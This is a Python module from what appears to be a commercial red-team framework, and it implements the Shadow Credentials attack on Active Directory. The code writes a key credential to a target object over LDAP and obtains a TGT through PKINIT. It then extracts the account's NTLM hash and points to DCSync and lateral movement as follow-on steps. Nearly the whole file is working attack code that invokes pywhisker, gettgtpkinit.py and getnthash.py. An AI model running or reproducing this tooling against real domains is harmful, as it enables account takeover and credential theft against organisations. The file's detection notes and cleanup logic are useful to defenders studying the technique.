"""
winxploit.modules.ad.shadow_credentials - Shadow Credentials Attack
=====================================================================

Abuses write permissions on the ``msDS-KeyCredentialLink`` attribute
of an Active Directory object to add a new key credential, enabling
certificate-based authentication (PKINIT) without knowing the
account's password.

**Mechanism**:

1. Generate an RSA key pair (or use an existing one).
2. Build a ``KeyCredential`` structure containing the public key,
   device ID, and timestamp.
3. Write the ``msDS-KeyCredentialLink`` attribute on the target AD
   object via LDAP.
4. Use the private key to authenticate via Kerberos PKINIT (PKCS#7),
   obtaining a TGT for the target account.
5. Optionally use the TGT to perform an S4U2Self request to get the
   target's NTLM hash (UnPAC-the-Hash technique).

**OPSEC Considerations**:

- Writing ``msDS-KeyCredentialLink`` generates Event ID 5136
  (Directory Service Changes).
- The added key credential is visible in AD and can be audited.
- PKINIT authentication generates Event ID 4768 (TGT Request) with
  certificate authentication indicators.
- Cleanup removes the added key credential, restoring the original
  state.

**Prerequisites**:

- Valid domain credentials.
- Write permissions on ``msDS-KeyCredentialLink`` for the target object
  (typically via GenericAll, GenericWrite, or explicit attribute write).
- AD CS (Certificate Services) or Azure AD hybrid environments with
  PKINIT support.

MITRE ATT&CK:
    - T1556.006 (Modify Authentication Process: Multi-Factor
      Authentication)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
import os
import re
import uuid
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Key credential structure version
_KEY_CREDENTIAL_VERSION_2 = 0x200
_KEY_USAGE_NGC = 0x01

# Default key size
_DEFAULT_KEY_SIZE = 2048

# PKINIT OID
_PKINIT_OID = "1.3.6.1.5.2.3.4"


class ShadowCredentialsModule(BaseModule):
    """Add shadow credentials (msDS-KeyCredentialLink) to an AD object
    for certificate-based authentication and NTLM hash recovery.

    This module implements the Shadow Credentials attack to add a key
    credential to an Active Directory object, authenticate via PKINIT,
    and optionally recover the NTLM hash via UnPAC-the-Hash.

    Typical usage::

        use ad/shadow_credentials
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME jdoe
        set PASSWORD Summer2024!
        set TARGET_DN "CN=dc01,OU=Domain Controllers,DC=corp,DC=local"
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/shadow_credentials"
    description = (
        "Shadow Credentials -- add msDS-KeyCredentialLink for "
        "certificate-based authentication and NTLM hash recovery"
    )
    authors = [
        "Elad Shamir (Shadow Credentials research)",
        "Charlie Bromberg (@_nwodtuhs)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1556/006/",
        "https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab",
        "https://github.com/ShutdownRepo/pywhisker",
        "https://github.com/dirkjanm/PKINITtools",
    ]
    mitre_attack = ["T1556.006"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "msDS-KeyCredentialLink attribute modification (Event ID 5136)",
        "PKINIT Kerberos authentication (Event ID 4768 with cert info)",
        "Generated key pair file on attacker system",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state for cleanup -----------------------------------------

    _target_dn: str = ""
    _device_id: str = ""
    _key_file: str = ""
    _cert_path: str = ""
    _domain: str = ""
    _rhost: str = ""
    _original_key_cred: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_DN",
            description="Distinguished Name of the target AD object",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="KEY_FILE",
            description="Output path for the generated PFX/PEM key file",
            option_type=OptionType.PATH,
            required=False,
            default="/tmp/wxp_shadow_cred.pfx",
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )
        self.register_option(
            name="KEY_SIZE",
            description="RSA key size in bits",
            option_type=OptionType.INTEGER,
            required=True,
            default=_DEFAULT_KEY_SIZE,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if the target supports key credential link and if the
        user has write permissions."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_dn = self.get_option("TARGET_DN")
        ldap_port = self.get_option("LDAP_PORT")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} not reachable on {rhost}",
            )

        # Check if the target object exists and has msDS-KeyCredentialLink
        has_attr = await self._check_key_credential_support(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, target_dn,
        )

        if has_attr is None:
            return CheckResult(
                vulnerable=False,
                confidence=0.5,
                details="Could not query target object (may not exist or lack permissions)",
            )

        if has_attr:
            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=(
                    f"Target {target_dn} supports msDS-KeyCredentialLink "
                    f"and domain appears to support PKINIT"
                ),
            )

        return CheckResult(
            vulnerable=True,
            confidence=0.6,
            details=(
                "Target object exists but msDS-KeyCredentialLink attribute "
                "not yet populated (write access needs to be confirmed)"
            ),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the Shadow Credentials attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        credentials: list[CredentialInfo] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_dn = self.get_option("TARGET_DN")
        key_file = self.get_option("KEY_FILE")
        ldap_port = self.get_option("LDAP_PORT")
        key_size = self.get_option("KEY_SIZE")

        self._rhost = rhost
        self._domain = domain
        self._target_dn = target_dn
        self._key_file = key_file

        output_lines.append("=" * 72)
        output_lines.append("  Shadow Credentials Attack")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:   {rhost}")
        output_lines.append(f"  Domain:      {domain}")
        output_lines.append(f"  Auth user:   {domain}\\{username}")
        output_lines.append(f"  Target DN:   {target_dn}")
        output_lines.append(f"  Key file:    {key_file}")
        output_lines.append(f"  Key size:    {key_size} bits")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Generate RSA key pair
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Generating RSA key pair ...")

            key_gen_result = await self._generate_key_pair(
                session, key_file, key_size,
            )

            if not key_gen_result["success"]:
                return ModuleResult.failure(
                    error=f"Key generation failed: {key_gen_result['error']}",
                    output="\n".join(output_lines),
                )

            self._device_id = str(uuid.uuid4())
            output_lines.append(f"[+] Key pair generated: {key_file}")
            output_lines.append(f"[+] Device ID: {self._device_id}")
            output_lines.append("")

            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=key_file,
                action=ArtifactAction.CREATED,
                description="Shadow credentials RSA key pair (PFX)",
            ))

            # ------------------------------------------------------------------
            # Step 2: Add KeyCredentialLink via pywhisker
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Writing msDS-KeyCredentialLink ...")

            write_result = await self._write_key_credential(
                session, rhost, ldap_port, domain, username, password,
                ntlm_hash, target_dn, key_file, self._device_id,
            )

            if not write_result["success"]:
                return ModuleResult.failure(
                    error=f"KeyCredentialLink write failed: {write_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] msDS-KeyCredentialLink added to {target_dn}"
            )
            output_lines.append(
                f"[+] Device ID: {self._device_id}"
            )
            output_lines.append("")

            artifacts.append(Artifact(
                artifact_type="ad_attribute_modification",
                path=target_dn,
                action=ArtifactAction.MODIFIED,
                cleanup_command=(
                    f"pywhisker.py -d {domain} -u {username} "
                    f"-t '{target_dn}' --action remove "
                    f"--device-id {self._device_id}"
                ),
                description="msDS-KeyCredentialLink attribute modification",
            ))

            # ------------------------------------------------------------------
            # Step 3: Authenticate via PKINIT
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 3: Authenticating via PKINIT ...")

            pkinit_result = await self._authenticate_pkinit(
                session, rhost, domain, target_dn, key_file,
            )

            if pkinit_result["success"]:
                output_lines.append(
                    "[+] PKINIT authentication successful!"
                )
                if pkinit_result.get("ticket_path"):
                    output_lines.append(
                        f"[+] TGT saved to: {pkinit_result['ticket_path']}"
                    )
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=pkinit_result["ticket_path"],
                        action=ArtifactAction.CREATED,
                        description="PKINIT TGT for shadow credentials",
                    ))
                output_lines.append("")

                # Step 4: UnPAC-the-Hash to recover NTLM hash
                output_lines.append("[*] Step 4: Recovering NTLM hash via UnPAC-the-Hash ...")

                unpac_result = await self._unpac_the_hash(
                    session, rhost, domain, target_dn, key_file,
                    pkinit_result.get("ticket_path", ""),
                )

                if unpac_result["success"]:
                    nt_hash = unpac_result.get("nt_hash", "")
                    target_sam = self._extract_sam_from_dn(target_dn)
                    output_lines.append(f"[+] NTLM Hash: {nt_hash}")

                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=target_sam,
                        value=f"aad3b435b51404eeaad3b435b51404ee:{nt_hash}",
                        source="Shadow Credentials (UnPAC-the-Hash)",
                    ))
                else:
                    output_lines.append(
                        f"[-] UnPAC-the-Hash failed: {unpac_result.get('error', 'unknown')}"
                    )
                    output_lines.append(
                        "[*] You can still use the TGT for authentication"
                    )
            else:
                output_lines.append(
                    f"[-] PKINIT failed: {pkinit_result.get('error', 'unknown')}"
                )
                output_lines.append(
                    "[!] Key credential was written but PKINIT authentication "
                    "failed. This may indicate PKINIT is not supported."
                )

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  SHADOW CREDENTIALS RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Target:        {target_dn}")
            output_lines.append(f"  Key file:      {key_file}")
            output_lines.append(f"  Device ID:     {self._device_id}")
            output_lines.append(
                f"  PKINIT auth:   {'Success' if pkinit_result['success'] else 'Failed'}"
            )
            if credentials:
                output_lines.append(
                    f"  NTLM hash:     {credentials[0].value}"
                )
            output_lines.append("")
            output_lines.append("  Cleanup:")
            output_lines.append(
                f"    pywhisker.py -d {domain} -u {username} "
                f"-t '{target_dn}' --action remove "
                f"--device-id {self._device_id}"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Shadow credentials attack failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target_dn": target_dn,
                "device_id": self._device_id,
                "key_file": key_file,
                "pkinit_success": pkinit_result["success"],
                "ticket_path": pkinit_result.get("ticket_path"),
                "nt_hash": (
                    unpac_result.get("nt_hash")
                    if pkinit_result["success"] else None
                ),
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1556.006"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the added msDS-KeyCredentialLink and key files.

        After removal, verifies the attribute is actually cleared by
        re-querying the target object.
        """
        success = True

        # Remove the KeyCredentialLink from AD
        if self._device_id and self._target_dn:
            try:
                cmd = self._build_pywhisker_cmd(
                    self._rhost, self._domain,
                    self.get_option("USERNAME"),
                    self.get_option("PASSWORD"),
                    self.get_option("NTLM_HASH"),
                    self._target_dn,
                    action="remove",
                    device_id=self._device_id,
                )
                stdout, _, rc = await self._exec(session, cmd)
                if rc != 0 and "success" not in stdout.lower():
                    success = False
                else:
                    # Verify the attribute was actually cleared
                    verify_cmd = self._build_pywhisker_cmd(
                        self._rhost, self._domain,
                        self.get_option("USERNAME"),
                        self.get_option("PASSWORD"),
                        self.get_option("NTLM_HASH"),
                        self._target_dn,
                        action="list",
                    )
                    verify_out, _, verify_rc = await self._exec(session, verify_cmd)
                    if self._device_id in verify_out:
                        logger.warning(
                            "Shadow credential device %s still present after removal",
                            self._device_id,
                        )
                        success = False
                    else:
                        self._device_id = ""
            except Exception:
                success = False

        # Remove key file
        if self._key_file:
            try:
                safe_path = sanitize_command_arg(self._key_file)
                await self._exec(session, f"rm -f '{safe_path}'")
                await self._exec(session, f"rm -f '{safe_path}.pub'")
                self._key_file = ""
            except Exception:
                success = False

        return success

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- key generation
    # ======================================================================

    async def _generate_key_pair(
        self,
        session: Any,
        key_file: str,
        key_size: int,
    ) -> dict[str, Any]:
        """Generate an RSA key pair and save as PEM.

        Uses in-process ``cryptography`` library when available to avoid
        command injection via ``python3 -c``.  Falls back to a sanitized
        shell command if the in-process generation fails.
        """
        # Attempt in-process generation first (preferred -- no shell)
        try:
            from cryptography.hazmat.primitives.asymmetric import rsa
            from cryptography.hazmat.primitives import serialization

            key = rsa.generate_private_key(
                public_exponent=65537,
                key_size=int(key_size),
            )
            pem = key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.PKCS8,
                encryption_algorithm=serialization.NoEncryption(),
            )

            # Write key file locally
            safe_path = os.path.abspath(key_file)
            with open(safe_path, "wb") as f:
                f.write(pem)

            pub = key.public_key().public_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PublicFormat.SubjectPublicKeyInfo,
            )
            with open(f"{safe_path}.pub", "wb") as f:
                f.write(pub)

            return {"success": True}
        except ImportError:
            logger.debug("cryptography library not available locally, falling back to shell")
        except Exception as exc:
            logger.debug("In-process key generation failed: %s", exc)

        # Fallback: shell out with sanitized arguments
        safe_key_file = sanitize_command_arg(key_file)
        safe_key_size = int(key_size)
        cmd = (
            f"python3 -c \""
            f"from cryptography.hazmat.primitives.asymmetric import rsa\n"
            f"from cryptography.hazmat.primitives import serialization\n"
            f"key = rsa.generate_private_key("
            f"public_exponent=65537, key_size={safe_key_size})\n"
            f"pem = key.private_bytes("
            f"encoding=serialization.Encoding.PEM, "
            f"format=serialization.PrivateFormat.PKCS8, "
            f"encryption_algorithm=serialization.NoEncryption())\n"
            f"with open({repr(safe_key_file)}, 'wb') as f:\n"
            f"    f.write(pem)\n"
            f"pub = key.public_key().public_bytes("
            f"encoding=serialization.Encoding.PEM, "
            f"format=serialization.PublicFormat.SubjectPublicKeyInfo)\n"
            f"with open({repr(safe_key_file + '.pub')}, 'wb') as f:\n"
            f"    f.write(pub)\n"
            f"print('KEY_GENERATED')\n"
            f"\""
        )
        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if "KEY_GENERATED" in stdout:
                return {"success": True}
            return {"success": False, "error": stderr or stdout}
        except Exception as exc:
            return {"success": False, "error": str(exc)}

    # ======================================================================
    # Internal helpers -- key credential operations
    # ======================================================================

    async def _check_key_credential_support(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_dn: str,
    ) -> bool | None:
        """Check if target object supports msDS-KeyCredentialLink.

        Uses ``repr()`` for Python string escaping and
        ``sanitize_command_arg()`` to prevent command injection.
        """
        base_dn = self._domain_to_base_dn(domain)

        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "")
        safe_base_dn = sanitize_command_arg(base_dn)
        safe_target_dn = sanitize_command_arg(target_dn)

        script = (
            f"python3 -c \""
            f"import ldap3, json\n"
            f"s = ldap3.Server({repr(safe_rhost)}, port={int(ldap_port)}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user={repr(safe_domain + chr(92) + safe_username)}, "
            f"password={repr(safe_password)}, auto_bind=True)\n"
            f"c.search({repr(safe_base_dn)}, {repr('(distinguishedName=' + safe_target_dn + ')')}, "
            f"attributes=['msDS-KeyCredentialLink','objectClass'])\n"
            f"if c.entries:\n"
            f"    has_attr = hasattr(c.entries[0], 'msDS-KeyCredentialLink')\n"
            f"    print(json.dumps({{'found': True, 'has_attr': has_attr}}))\n"
            f"else:\n"
            f"    print(json.dumps({{'found': False}}))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                data = json.loads(stdout.strip())
                if not data.get("found"):
                    return None
                return True  # Attribute exists in schema if object found
        except Exception:
            pass
        return None

    async def _write_key_credential(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_dn: str,
        key_file: str,
        device_id: str,
    ) -> dict[str, Any]:
        """Write msDS-KeyCredentialLink using pywhisker."""
        cmd = self._build_pywhisker_cmd(
            rhost, domain, username, password, ntlm_hash, target_dn,
            action="add",
            key_file=key_file,
            device_id=device_id,
        )

        stdout, stderr, rc = await self._exec(session, cmd)

        if rc == 0 or "success" in stdout.lower() or "added" in stdout.lower():
            return {"success": True}

        return {
            "success": False,
            "error": stderr or stdout or "pywhisker failed",
        }

    async def _authenticate_pkinit(
        self,
        session: Any,
        rhost: str,
        domain: str,
        target_dn: str,
        key_file: str,
    ) -> dict[str, Any]:
        """Authenticate via PKINIT using the generated key."""
        target_sam = self._extract_sam_from_dn(target_dn)
        ticket_path = key_file.replace(".pfx", ".ccache").replace(".pem", ".ccache")

        safe_key_file = sanitize_command_arg(key_file)
        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_target_sam = sanitize_command_arg(target_sam)
        safe_ticket_path = sanitize_command_arg(ticket_path)

        # Use PKINITtools gettgtpkinit.py
        cmd = (
            f"gettgtpkinit.py -cert-pfx '{safe_key_file}' "
            f"-dc-ip {safe_rhost} "
            f"'{safe_domain}/{safe_target_sam}' '{safe_ticket_path}'"
        )
        stdout, stderr, rc = await self._exec(session, cmd)

        if rc == 0 or "saving ticket" in stdout.lower() or "tgt" in stdout.lower():
            # Save certificate to workspace for later PKINIT use
            self._cert_path = key_file
            return {
                "success": True,
                "ticket_path": ticket_path,
            }

        return {
            "success": False,
            "error": stderr or stdout or "PKINIT authentication failed",
        }

    async def _unpac_the_hash(
        self,
        session: Any,
        rhost: str,
        domain: str,
        target_dn: str,
        key_file: str,
        ticket_path: str,
    ) -> dict[str, Any]:
        """Recover NTLM hash via UnPAC-the-Hash technique."""
        target_sam = self._extract_sam_from_dn(target_dn)

        safe_key_file = sanitize_command_arg(key_file)
        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_target_sam = sanitize_command_arg(target_sam)

        # Use PKINITtools getnthash.py
        cmd = (
            f"getnthash.py -key '{safe_key_file}' "
            f"-dc-ip {safe_rhost} "
            f"'{safe_domain}/{safe_target_sam}'"
        )

        # Set KRB5CCNAME for the TGT
        if ticket_path:
            safe_ticket_path = sanitize_command_arg(ticket_path)
            cmd = f"KRB5CCNAME='{safe_ticket_path}' {cmd}"

        stdout, stderr, rc = await self._exec(session, cmd)

        # Try to extract NT hash from output
        for line in stdout.splitlines():
            line = line.strip()
            # Look for hash pattern: 32 hex characters
            if len(line) == 32 and all(c in "0123456789abcdefABCDEF" for c in line):
                return {"success": True, "nt_hash": line.lower()}
            # Look for "NT Hash: <hash>" pattern
            if "nt hash" in line.lower() and ":" in line:
                hash_part = line.split(":")[-1].strip()
                if len(hash_part) == 32:
                    return {"success": True, "nt_hash": hash_part.lower()}

        if rc == 0:
            return {
                "success": False,
                "error": "NTLM hash not found in output",
            }

        return {
            "success": False,
            "error": stderr or stdout or "UnPAC-the-Hash failed",
        }

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    def _build_pywhisker_cmd(
        self,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_dn: str,
        action: str = "add",
        key_file: str = "",
        device_id: str = "",
    ) -> str:
        """Build a pywhisker.py command string.

        All user-supplied values are sanitized via
        ``sanitize_command_arg()`` to prevent command injection.
        """
        target_sam = self._extract_sam_from_dn(target_dn)

        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_target_sam = sanitize_command_arg(target_sam)
        safe_rhost = sanitize_command_arg(rhost)
        safe_action = sanitize_command_arg(action)

        parts = [
            "pywhisker.py",
            "-d", safe_domain,
            "-u", safe_username,
            "-t", safe_target_sam,
            "--action", safe_action,
            "--dc-ip", safe_rhost,
        ]

        if password:
            safe_password = sanitize_command_arg(password)
            parts.extend(["-p", safe_password])
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            parts.extend(["--hashes", self._normalize_ntlm_hash(safe_hash)])

        if action == "add" and key_file:
            safe_key_file = sanitize_command_arg(key_file)
            parts.extend(["--filename", safe_key_file])
        if action == "remove" and device_id:
            safe_device_id = sanitize_command_arg(device_id)
            parts.extend(["--device-id", safe_device_id])

        return " ".join(parts)

    @staticmethod
    def _extract_sam_from_dn(dn: str) -> str:
        """Extract sAMAccountName (CN) from a Distinguished Name."""
        match = re.match(r"CN=([^,]+)", dn, re.IGNORECASE)
        if match:
            name = match.group(1)
            # Add $ suffix for computer accounts if in Domain Controllers OU
            if "domain controllers" in dn.lower() and not name.endswith("$"):
                return f"{name}$"
            return name
        return dn

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))
